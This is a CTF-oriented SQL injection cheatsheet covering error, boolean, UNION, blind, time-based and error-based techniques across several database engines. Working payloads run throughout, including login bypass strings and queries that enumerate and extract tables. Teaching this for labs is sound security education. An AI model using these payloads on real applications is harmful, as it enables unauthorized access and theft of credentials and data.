# SQL Injection (SQLi) — CTF Cheatsheet

**Scope:** Authorized CTFs, labs, and intentionally vulnerable applications.

---

# 1. Basic SQL Injection

## What it is

SQL injection happens when user input is inserted into a database query unsafely.

Example URL:

```text
/product?id=1
```

Possible backend query:

```sql
SELECT * FROM products WHERE id = 1;
```

If the parameter is handled unsafely, changing it may alter the SQL query.

---

## What to look for

```text
Product IDs
User IDs
Post IDs
Article IDs
Category IDs
Search fields
Login forms
Username fields
Email fields
Filters
Sorting
Pagination
Query parameters
API parameters
```

Common URLs:

```text
/product?id=1
/user?id=5
/article?id=10
/search?q=test
/category?id=3
/?page=2
/?sort=name
```

Interesting parameter names:

```text
id
uid
user
username
email
q
query
search
category
page
sort
order
filter
type
```

---

## Step 1 — Basic Detection

Try:

```text
'
```

URL:

```text
/product?id=1'
```

Encoded:

```text
/product?id=1%27
```

Also try:

```text
"
```

```text
')
```

```text
"))
```

## What success looks like

Look for:

```text
SQL syntax error
Database error
500 Internal Server Error
Different page output
Missing records
Unexpected record
Different HTTP status
```

Examples:

```text
You have an error in your SQL syntax
```

```text
SQLSTATE[42000]
```

```text
sqlite3.OperationalError
```

```text
PDOException
```

---

# 2. Boolean SQLi Confirmation

Before trying UNION, determine whether you can change query logic.

## Generic TRUE

```text
1 AND 1=1
```

## Generic FALSE

```text
1 AND 1=2
```

URL:

```text
?id=1 AND 1=1
```

versus:

```text
?id=1 AND 1=2
```

Encoded:

```text
?id=1%20AND%201%3D1
```

```text
?id=1%20AND%201%3D2
```

## CTF Marker Version

TRUE:

```text
?id=1 AND 'CTF'='CTF'
```

FALSE:

```text
?id=1 AND 'CTF'='FLAG'
```

## What success looks like

```text
TRUE → normal record/page

FALSE → empty page/different result
```

This tells you that your input is affecting SQL logic.

---

# 3. String-Based SQL Injection

## What to look for

Likely when parameters contain text:

```text
username
name
email
search
category
title
```

Example:

```text
/user?name=alice
```

Possible query:

```sql
SELECT * FROM users
WHERE username='alice';
```

## Generic Test

```text
'
```

Then:

```text
' OR '1'='1' -- -
```

## CTF Test

```text
' OR 'CTF'='CTF' -- -
```

Possible conceptual query:

```sql
SELECT * FROM users
WHERE username=''
OR 'CTF'='CTF'
-- -';
```

---

# 4. Login SQL Injection

## What to look for

```text
Login pages
Admin login
Username/password forms
Email/password forms
Authentication endpoints
```

Typical form:

```text
username=
password=
```

Possible unsafe query:

```sql
SELECT *
FROM users
WHERE username='$username'
AND password='$password';
```

## Generic Test

Username:

```text
' OR 1=1 -- -
```

or:

```text
admin' -- -
```

## CTF Test

```text
' OR 'CTF'='CTF' -- -
```

Or, when you know the account name:

```text
admin' -- -
```

## What success looks like

```text
Login succeeds unexpectedly
Admin page loads
Authentication behavior changes
Different error message
```

---

# 5. Finding the Number of Columns

This is usually necessary before UNION-based injection.

## What to look for

Good candidate when:

```text
A database record is displayed
Product page shows information
Article page returns columns
Search results are visible
Profile data appears
```

## ORDER BY Method

Try:

```text
?id=1 ORDER BY 1-- -
```

Then:

```text
?id=1 ORDER BY 2-- -
```

Then:

```text
?id=1 ORDER BY 3-- -
```

Continue:

```text
ORDER BY 4
ORDER BY 5
ORDER BY 6
```

until the page errors.

Example:

```text
ORDER BY 3 → works

ORDER BY 4 → error
```

Likely:

```text
3 columns
```

---

## UNION NULL Method

Try:

```text
' UNION SELECT NULL-- -
```

then:

```text
' UNION SELECT NULL,NULL-- -
```

then:

```text
' UNION SELECT NULL,NULL,NULL-- -
```

until it works.

---

# 6. UNION-Based SQL Injection

## What it is

UNION allows the result of your injected query to be combined with the application's original query.

## What to look for

```text
Visible database results
Product details
User profile output
Search results
Article content
Table data
Database-driven pages
```

If injected values appear directly on the page, UNION SQLi is especially useful.

---

## Generic Test

Assuming 3 columns:

```text
?id=-1 UNION SELECT 1,2,3-- -
```

Why use:

```text
-1
```

?

Because it may prevent the original database row from appearing, making your injected values easier to see.

---

## CTF Marker Test

```text
?id=-1 UNION SELECT 'COL1','COL2','COL3'-- -
```

If the page displays:

```text
COL2
```

you now know:

```text
Column 2 is visible
```

This is much easier to recognize than simply using:

```text
1,2,3
```

---

# 7. Database Fingerprinting

After confirming UNION SQLi, identify the database engine.

## MySQL / MariaDB

```sql
version()
```

```sql
database()
```

```sql
user()
```

Example:

```text
?id=-1 UNION SELECT 1,version(),3-- -
```

---

## PostgreSQL

```sql
version()
```

```sql
current_database()
```

```sql
current_user
```

Example:

```text
?id=-1 UNION SELECT 1,current_database(),3-- -
```

---

## Microsoft SQL Server

```sql
@@version
```

```sql
DB_NAME()
```

```sql
SYSTEM_USER
```

Example:

```text
?id=-1 UNION SELECT 1,@@version,3-- -
```

---

## SQLite

```sql
sqlite_version()
```

Example:

```text
?id=-1 UNION SELECT 1,sqlite_version(),3-- -
```

---

# 8. MySQL/MariaDB Enumeration

## What to look for

Once you know the database is MySQL/MariaDB, useful metadata exists in:

```text
information_schema
```

Important tables:

```text
information_schema.tables
information_schema.columns
```

---

## Find Current Database

### Generic

```text
?id=-1 UNION SELECT 1,database(),3-- -
```

Possible result:

```text
ctfdb
```

---

## Find Tables

### Generic

```text
?id=-1 UNION SELECT 1,table_name,3
FROM information_schema.tables
WHERE table_schema=database()-- -
```

### What to look for

Interesting table names:

```text
flag
flags
secret
secrets
users
user
admin
admins
accounts
credentials
challenge
ctf
tokens
notes
messages
```

---

## Find Columns

Suppose you discover:

```text
flags
```

Then:

```text
?id=-1 UNION SELECT 1,column_name,3
FROM information_schema.columns
WHERE table_name='flags'-- -
```

### What to look for

```text
flag
secret
value
content
data
token
password
message
```

---

## Extract the Flag

Suppose table:

```text
flags
```

column:

```text
flag
```

Then:

```text
?id=-1 UNION SELECT 1,flag,3 FROM flags-- -
```

Possible output:

```text
picoCTF{example_flag}
```

---

# 9. PostgreSQL Enumeration

## Find Database

```text
?id=-1 UNION SELECT 1,current_database(),3-- -
```

## Find Tables

```text
?id=-1 UNION SELECT 1,table_name,3
FROM information_schema.tables
WHERE table_schema='public'-- -
```

## Find Columns

```text
?id=-1 UNION SELECT 1,column_name,3
FROM information_schema.columns
WHERE table_name='flags'-- -
```

## Extract

```text
?id=-1 UNION SELECT 1,flag,3 FROM flags-- -
```

---

# 10. SQLite Enumeration

## What to look for

SQLite stores schema information in:

```text
sqlite_master
```

---

## Find Tables

```text
?id=-1 UNION SELECT 1,name,3
FROM sqlite_master
WHERE type='table'-- -
```

### CTF Goal

Look for:

```text
flag
flags
secret
users
admin
challenge
```

---

## View Table Schema

```text
?id=-1 UNION SELECT 1,sql,3
FROM sqlite_master
WHERE name='flags'-- -
```

This may return something similar to:

```sql
CREATE TABLE flags (
    id INTEGER,
    flag TEXT
)
```

---

## Extract Flag

```text
?id=-1 UNION SELECT 1,flag,3 FROM flags-- -
```

---

# 11. Boolean-Based Blind SQL Injection

## What it is

The database result itself is not displayed.

Instead, you determine whether a condition is TRUE or FALSE based on how the application responds.

## What to look for

```text
No SQL output
No useful database errors

BUT:

Record appears/disappears
Different message appears
Response length changes
HTTP status changes
Image appears/disappears
Login succeeds/fails
```

---

## Establish TRUE and FALSE

Generic:

```text
?id=1 AND 1=1
```

```text
?id=1 AND 1=2
```

CTF version:

```text
?id=1 AND 'CTF'='CTF'
```

```text
?id=1 AND 'CTF'='FLAG'
```

You need a reliable difference between these responses.

---

# 12. Extracting Data with Boolean Blind SQLi

Suppose you suspect:

```text
flags.flag
```

contains the flag.

You can ask TRUE/FALSE questions.

## First Character

```text
?id=1 AND SUBSTRING((SELECT flag FROM flags LIMIT 1),1,1)='C'
```

Meaning:

```text
Is character 1 equal to C?
```

If TRUE, test character 2:

```text
?id=1 AND SUBSTRING((SELECT flag FROM flags LIMIT 1),2,1)='T'
```

Then:

```text
?id=1 AND SUBSTRING((SELECT flag FROM flags LIMIT 1),3,1)='F'
```

---

# 13. Blind SQLi with ASCII

Testing every character individually is slow.

Use ASCII comparisons.

Example:

```text
?id=1 AND ASCII(
SUBSTRING((SELECT flag FROM flags LIMIT 1),1,1)
)>77
```

This asks:

```text
Is the ASCII value of character 1 greater than 77?
```

Then perform binary searching:

```text
>64?
>96?
>80?
>72?
```

until the character is identified.

## CTF Workflow

```text
Character > midpoint?
       |
   YES / NO
    |
Reduce search space
    |
Repeat
```

This is much faster than:

```text
a?
b?
c?
d?
...
```

---

# 14. Finding Flag Length with Blind SQLi

Before extracting every character, determine the length.

Example MySQL:

```text
?id=1 AND LENGTH(
(SELECT flag FROM flags LIMIT 1)
)=20
```

Try different values.

Better:

```text
?id=1 AND LENGTH(
(SELECT flag FROM flags LIMIT 1)
)>20
```

Use binary search.

Once you know:

```text
Flag length = 34
```

you know exactly how many characters must be extracted.

---

# 15. Time-Based Blind SQL Injection

## What it is

Sometimes:

```text
TRUE and FALSE responses look identical
```

But the database can deliberately delay the response.

You use:

```text
Response time
```

as the TRUE/FALSE signal.

---

## What to look for

```text
No visible SQL output
No useful SQL errors
No reliable page differences
Stable network response time
```

---

## MySQL / MariaDB

### Generic Test

```text
?id=1 AND SLEEP(5)
```

Conditional:

```text
?id=1 AND IF(1=1,SLEEP(5),0)
```

## CTF Test

Suppose:

```text
flags.flag
```

contains the flag.

```text
?id=1 AND IF(
SUBSTRING((SELECT flag FROM flags LIMIT 1),1,1)='C',
SLEEP(5),
0
)
```

Meaning:

```text
If character 1 = C
→ wait 5 seconds

Otherwise
→ respond normally
```

---

# 16. PostgreSQL Time-Based

Function:

```sql
pg_sleep(5)
```

Simple probe:

```text
';SELECT pg_sleep(5)-- 
```

The exact conditional form depends on the query context.

---

# 17. Microsoft SQL Server Time-Based

```text
'; WAITFOR DELAY '0:0:5'--
```

If the response consistently waits approximately five seconds, your injected SQL is being executed.

---

# 18. Error-Based SQL Injection

## What it is

Instead of returning injected query data normally, the database leaks information inside an error message.

## What to look for

Applications exposing:

```text
Detailed SQL errors
Stack traces
Database exceptions
Debug mode
PDO errors
Driver errors
```

Especially:

```text
MySQL/MariaDB errors
SQLSTATE errors
Database function errors
```

---

## MySQL/MariaDB Examples

Older environments may support:

```text
' AND extractvalue(1,concat(0x7e,database()))-- -
```

or:

```text
' AND updatexml(1,concat(0x7e,database()),1)-- -
```

Possible error:

```text
XPATH syntax error: '~ctfdb'
```

That reveals:

```text
ctfdb
```

inside the error.

These techniques depend on database version.

---

# 19. URL Testing

A sanitized form does not necessarily mean the server rejects the same characters.

Suppose the browser gives you:

```text
/product?id=1
```

but the field only accepts numbers.

Try editing the actual parameter:

```text
/product?id=1 AND 1=1
```

Encoded:

```text
/product?id=1%20AND%201%3D1
```

Or:

```text
/product?id=1%27
```

---

## What to look for

Whenever you see:

```text
?
```

inspect every parameter.

Example:

```text
/products?id=1&category=books&sort=name&page=1
```

Test:

```text
id
category
sort
page
```

individually.

Do not assume only:

```text
id
```

can be injectable.

---

# 20. Search Parameters

Example:

```text
/search?q=phone
```

## What to look for

```text
Search
Keyword
Query
Category
Tag
Filter
```

Possible backend:

```sql
SELECT *
FROM products
WHERE name LIKE '%phone%';
```

Start with:

```text
/search?q='
```

Then inspect behavior.

String-context tests may be more appropriate here than numeric tests.

---

# 21. Sort / ORDER Parameters

Parameters such as:

```text
?sort=name
?order=price
?direction=asc
```

are worth checking because applications may use them to construct:

```sql
ORDER BY name
```

rather than inserting them into a normal value comparison.

## What to look for

```text
Sort by
Order by
Ascending/descending
Column selectors
Table headers
```

The SQL context can differ from:

```text
?id=
```

so a payload that works for an ID parameter may not work for a sort parameter.

---

# 22. POST Parameters

Not every SQL injection appears in the URL.

Login:

```http
POST /login
```

Body:

```text
username=admin&password=test
```

Search:

```http
POST /search
```

Body:

```text
query=test
```

API:

```json
{
  "id": 1,
  "search": "test"
}
```

## What to look for

```text
Form bodies
JSON requests
API parameters
XHR/fetch requests
Hidden form fields
```

Use browser DevTools or your interception proxy to inspect the actual request.

---

# 23. SQL Comments

Comments are useful for removing the remainder of the original query.

## Common

```text
-- -
```

MySQL also commonly accepts:

```text
#
```

Examples:

```text
admin' -- -
```

```text
' OR 1=1-- -
```

Why comments matter:

Original:

```sql
SELECT *
FROM users
WHERE username='$USER'
AND password='$PASS';
```

Injected username:

```text
admin' -- -
```

Conceptually:

```sql
SELECT *
FROM users
WHERE username='admin'
-- -' AND password='...';
```

Everything after the comment is ignored.

---

# 24. URL Encoding for SQLi

Useful encodings:

| Character | Encoding |
| --------- | -------- |
| `'`       | `%27`    |
| `"`       | `%22`    |
| space     | `%20`    |
| `=`       | `%3D`    |
| `#`       | `%23`    |
| `(`       | `%28`    |
| `)`       | `%29`    |
| `+`       | `%2B`    |

Example:

```text
' OR 1=1-- -
```

becomes:

```text
%27%20OR%201%3D1--%20-
```

Example URL:

```text
/login?user=%27%20OR%201%3D1--%20-
```

---

# 25. SQLi Success Indicators

## Basic SQLi

```text
' creates SQL/database error
```

## Boolean SQLi

```text
1=1 → one response
1=2 → different response
```

## UNION SQLi

```text
COL1/COL2/COL3 appears on page
```

## Blind SQLi

```text
TRUE/FALSE condition controls page behavior
```

## Time-Based SQLi

```text
TRUE condition causes predictable delay
```

## Error-Based SQLi

```text
Injected information appears in database error
```

---

# 26. What to Look for — Fast CTF Reference

```text
LOGIN FORM
→ Authentication SQLi

?id=123
→ Numeric SQLi
→ UNION SQLi

?name=alice
→ String SQLi

SEARCH BOX
→ String SQLi
→ UNION SQLi

PRODUCT PAGE
→ UNION SQLi

ARTICLE PAGE
→ UNION SQLi

PROFILE PAGE
→ UNION SQLi

TRUE/FALSE PAGE DIFFERENCE
→ Boolean Blind SQLi

NO VISIBLE DIFFERENCE
BUT DELAY WORKS
→ Time-Based SQLi

DETAILED SQL ERRORS
→ Error-Based SQLi

sort=
order=
filter=
→ SQL context worth testing

POST / JSON PARAMETERS
→ SQLi may exist without appearing in URL
```

---

# 27. Interesting CTF Database Names

Once enumeration works, prioritize suspicious names.

## Tables

```text
flag
flags
secret
secrets
ctf
challenge
users
user
admin
admins
accounts
credentials
tokens
notes
messages
config
```

## Columns

```text
flag
secret
value
content
data
token
password
passwd
username
message
key
```

---

# 28. Pocket SQLi Cheatsheet

```text
BASIC DETECTION

'
"
')
```

```text
BOOLEAN

TRUE:
AND 1=1

FALSE:
AND 1=2

CTF TRUE:
AND 'CTF'='CTF'

CTF FALSE:
AND 'CTF'='FLAG'
```

```text
LOGIN

' OR 1=1-- -

admin'-- -
```

```text
COLUMN COUNT

ORDER BY 1-- -
ORDER BY 2-- -
ORDER BY 3-- -
```

```text
UNION

Generic:
UNION SELECT 1,2,3-- -

CTF:
UNION SELECT 'COL1','COL2','COL3'-- -
```

```text
MYSQL

database()
version()
user()

Tables:
information_schema.tables

Columns:
information_schema.columns
```

```text
POSTGRESQL

current_database()
current_user
version()
```

```text
MSSQL

DB_NAME()
SYSTEM_USER
@@version
```

```text
SQLITE

sqlite_version()
sqlite_master
```

```text
BLIND

SUBSTRING()
ASCII()
LENGTH()
```

```text
TIME

MySQL:
SLEEP(5)

PostgreSQL:
pg_sleep(5)

MSSQL:
WAITFOR DELAY '0:0:5'
```

---

# 29. CTF SQLi Workflow

```text
1. Find database-backed input
        ↓
2. Send '
        ↓
3. Compare TRUE/FALSE
   1=1 vs 1=2
        ↓
4. Identify numeric/string context
        ↓
5. Find column count
   ORDER BY
        ↓
6. Try UNION SELECT
        ↓
7. Use COL1/COL2/COL3 markers
        ↓
8. Identify DBMS
        ↓
9. Enumerate tables
        ↓
10. Enumerate columns
        ↓
11. Look for flag/secret tables
        ↓
12. Extract flag
```

If UNION output is unavailable:

```text
Boolean Blind
      ↓
Character extraction
```

If TRUE/FALSE responses are indistinguishable:

```text
Time-Based Blind
```

If detailed database errors are exposed:

```text
Error-Based SQLi
```

The most useful SQLi habit during a CTF is:

**Detect → Confirm → Identify Context → Enumerate → Extract**

rather than immediately throwing large payload lists at every parameter.
